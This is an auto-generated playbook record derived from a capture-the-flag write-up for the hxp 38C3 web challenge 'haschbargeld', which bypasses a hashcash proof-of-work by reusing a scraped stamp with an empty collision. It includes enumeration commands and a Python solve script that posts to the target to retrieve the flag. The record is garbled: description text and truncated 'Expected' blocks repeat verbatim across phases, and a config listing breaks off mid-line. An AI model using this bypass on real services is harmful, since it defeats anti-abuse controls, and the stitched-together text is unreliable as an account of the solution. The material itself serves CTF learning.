# haschbargeld

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-66568328DFAEA15A`
> Repository: siunam321/CTF-Writeups
> Original path: hxp-38C3-CTF/Web/haschbargeld/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/hxp-38C3-CTF/Web/haschbargeld/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Hxp 38 C 3 CTF
**Difficulty:** 

## Description

Solved by: @siunam Contributor: @ozetta 123 solves / 76 points Author: @yyyyyyy Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Concept

Solved by: @siunam Contributor: @ozetta 123 solves / 76 points Author: @yyyyyyy Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for haschbargeld and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

burpsuite, python, strings, file, hashcat, git, docker

## Phases

### enumeration: Enumeration

Index page: When we go to the index page, we are met with an alert box: "we got the setup timed out!" Hmm... No idea what that is. After clicking off the alert box, we can see that this page has 2 input boxes, a element, and a "Go!" button: Let's try to submit some random stuff: Burp Suite HTTP history: When we clicked the "Go!" button, it'll send a POST request to /post_comment.php with parameter hc_stamp, hc_contract, hc_collision, username, comment, and timeout. Again, no idea what it does. L

```bash
┌[siunam♥Mercury]-(~/ctf/hxp-38C3-CTF/Web/haschbargeld)-[2024.12.30|19:44:10(HKT)]
└> file haschbargeld-b96b408667d332b4.tar.xz
haschbargeld-b96b408667d332b4.tar.xz: XZ compressed data, checksum CRC64
┌[siunam♥Mercury]-(~/ctf/hxp-38C3-CTF/Web/haschbargeld)-[2024.12.30|19:44:11(HKT)]
└> tar xvf haschbargeld-b96b408667d332b4.tar.xz
haschbargeld/
haschbargeld/Dockerfile
haschbargeld/compose.yml
haschbargeld/flag.txt
haschbargeld/setup.sh
```

**Expected:** [...]
RUN /setup.sh && rm /setup.sh
...
[...]
cat >/etc/nginx/sites-enabled/default  cd haschbargeld                
┌[siunam♥Mercury]-(~/ctf/hxp-38C3-CTF/Web/haschbargeld/haschbargeld)-[2024.12.30|20:19:15(HKT)]
└> docker compose up --build -d
[...]
...
┌[siunam♥Mercury]-(~/ctf/hxp-38C3-CTF/Web/haschbargeld/haschbargeld)-[2024.12.30|20:20:21(HKT)]
└> ls -lah hashcash-js 
total 8.0K
drwxr-xr-x 2 root   root   4.0K Dec 30 20:14 .
drwx------ 3 siunam siunam 4.0K Dec 30 20:08 ..
...
root@bbacbab00062:/# cat >/etc/nginx/sites-enabled/default <<EOF
server {
    listen 80 default_server;
    listen [::]:80 default_server;
    root /var/www/html;
    index makecomment.php;
    server_name _;
    location / {
        try_files \$uri \$uri/ =404;
    }
    location ~ \

### enumeration: Enumeration (command 2)

Index page: When we go to the index page, we are met with an alert box: "we got the setup timed out!" Hmm... No idea what that is. After clicking off the alert box, we can see that this page has 2 input boxes, a element, and a "Go!" button: Let's try to submit some random stuff: Burp Suite HTTP history: When we clicked the "Go!" button, it'll send a POST request to /post_comment.php with parameter hc_stamp, hc_contract, hc_collision, username, comment, and timeout. Again, no idea what it does. L

```bash
cd /var/www/html
[...]
git init .
git remote add origin 'https://github.com/007/hashcash-js.git'
git fetch origin d967644776e91e37dc45978e801bbf1cddbaaf1c
git checkout d967644776e91e37dc45978e801bbf1cddbaaf1c
```

**Expected:** [...]
RUN /setup.sh && rm /setup.sh
...
[...]
cat >/etc/nginx/sites-enabled/default  cd haschbargeld                
┌[siunam♥Mercury]-(~/ctf/hxp-38C3-CTF/Web/haschbargeld/haschbargeld)-[2024.12.30|20:19:15(HKT)]
└> docker compose up --build -d
[...]
...
┌[siunam♥Mercury]-(~/ctf/hxp-38C3-CTF/Web/haschbargeld/haschbargeld)-[2024.12.30|20:20:21(HKT)]
└> ls -lah hashcash-js 
total 8.0K
drwxr-xr-x 2 root   root   4.0K Dec 30 20:14 .
drwx------ 3 siunam siunam 4.0K Dec 30 20:08 ..
...
root@bbacbab00062:/# cat >/etc/nginx/sites-enabled/default <<EOF
server {
    listen 80 default_server;
    listen [::]:80 default_server;
    root /var/www/html;
    index makecomment.php;
    server_name _;
    location / {
        try_files \$uri \$uri/ =404;
    }
    location ~ \

### enumeration: Enumeration (command 3)

Index page: When we go to the index page, we are met with an alert box: "we got the setup timed out!" Hmm... No idea what that is. After clicking off the alert box, we can see that this page has 2 input boxes, a element, and a "Go!" button: Let's try to submit some random stuff: Burp Suite HTTP history: When we clicked the "Go!" button, it'll send a POST request to /post_comment.php with parameter hc_stamp, hc_contract, hc_collision, username, comment, and timeout. Again, no idea what it does. L

```bash
sed -i "s!ThIsIsAtEsT!$(md5sum /flag.txt)!" hc_config.php
sed -i s/12/31/ hc_config.php
sed -i s/60/1/ hashcash.php
```

**Expected:** [...]
RUN /setup.sh && rm /setup.sh
...
[...]
cat >/etc/nginx/sites-enabled/default  cd haschbargeld                
┌[siunam♥Mercury]-(~/ctf/hxp-38C3-CTF/Web/haschbargeld/haschbargeld)-[2024.12.30|20:19:15(HKT)]
└> docker compose up --build -d
[...]
...
┌[siunam♥Mercury]-(~/ctf/hxp-38C3-CTF/Web/haschbargeld/haschbargeld)-[2024.12.30|20:20:21(HKT)]
└> ls -lah hashcash-js 
total 8.0K
drwxr-xr-x 2 root   root   4.0K Dec 30 20:14 .
drwx------ 3 siunam siunam 4.0K Dec 30 20:08 ..
...
root@bbacbab00062:/# cat >/etc/nginx/sites-enabled/default <<EOF
server {
    listen 80 default_server;
    listen [::]:80 default_server;
    root /var/www/html;
    index makecomment.php;
    server_name _;
    location / {
        try_files \$uri \$uri/ =404;
    }
    location ~ \

### exploitation: Exploitation

Armed with the above information, as long as we have a valid, not expired stamp, we can get the flag! How do we get a valid stamp? Well, makecomment.php will generate one for us: So, to get the flag, we need to: 1. Get a valid stamp in makecomment.php 2. Send POST parameter hc_stamp=, hc_contract=31, and hc_collision= To automate the above steps, I have written the following Python solve script: solve.py Flag: <REDACTED_FLAG>

```php
// generate a stamp
function hc_CreateStamp()
{
    global $hc_salt, $hc_contract, $hc_maxcoll;
    $ip = $_SERVER['REMOTE_ADDR'];
    $now = intval(time() / 1);

    // create stamp
    // stamp = hash of time (in minutes) . user ip . salt value
    $stamp = hc_HashFunc($now . $ip . $hc_salt);

    //embed stamp in page
    echo "\n";
    echo "\n";
    echo "\n";
}
```

**Expected:** [...]

...
┌[siunam♥Mercury]-(~/ctf/hxp-38C3-CTF/Web/haschbargeld)-[2024.12.30|21:43:50(HKT)]
└> python3 solve.py
[+] Valid stamp: 150f8cff
[+] <REDACTED_FLAG>

### exploitation: Exploitation (command 2)

Armed with the above information, as long as we have a valid, not expired stamp, we can get the flag! How do we get a valid stamp? Well, makecomment.php will generate one for us: So, to get the flag, we need to: 1. Get a valid stamp in makecomment.php 2. Send POST parameter hc_stamp=, hc_contract=31, and hc_collision= To automate the above steps, I have written the following Python solve script: solve.py Flag: <REDACTED_FLAG>

```python
#!/usr/bin/env python3
import requests
from bs4 import BeautifulSoup

class Solver:
    def __init__(self, baseUrl):
        self.baseUrl = baseUrl
        self.GET_FLAG_ENDPOINT = f'{self.baseUrl}/post_comment.php'

    def getStamp(self):
        soup = BeautifulSoup(requests.get(self.baseUrl).text, 'html.parser')
        stamp = soup.find('input', attrs={ 'id': 'hc_stamp' }).attrs['value']
        return stamp

    def getFlag(self, stamp):
        data = {
            'hc_stamp': stamp,
            'hc_contract': '31',
            'hc_collision': ''
        }
        responseText = requests.post(self.GET_FLAG_ENDPOINT, data=data).text
        flag = responseText.split()[-1]
        return flag

    def solve(self):
        stamp = self.getStamp()
        print(f'[+] Valid stamp: {stamp}')

        flag = self.getFlag(stamp)
        print(f'[+] {flag}')

if __name__ == '__main__':
    # baseUrl = 'http://localhost:30788' # for local testing
    baseUrl = 'http://{target_ip}:30788'
    solver = Solver(baseUrl)

    solver.solve()
```

**Expected:** [...]

...
┌[siunam♥Mercury]-(~/ctf/hxp-38C3-CTF/Web/haschbargeld)-[2024.12.30|21:43:50(HKT)]
└> python3 solve.py
[+] Valid stamp: 150f8cff
[+] <REDACTED_FLAG>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `hxp-38C3-CTF/Web/haschbargeld/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/hxp-38C3-CTF/Web/haschbargeld/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
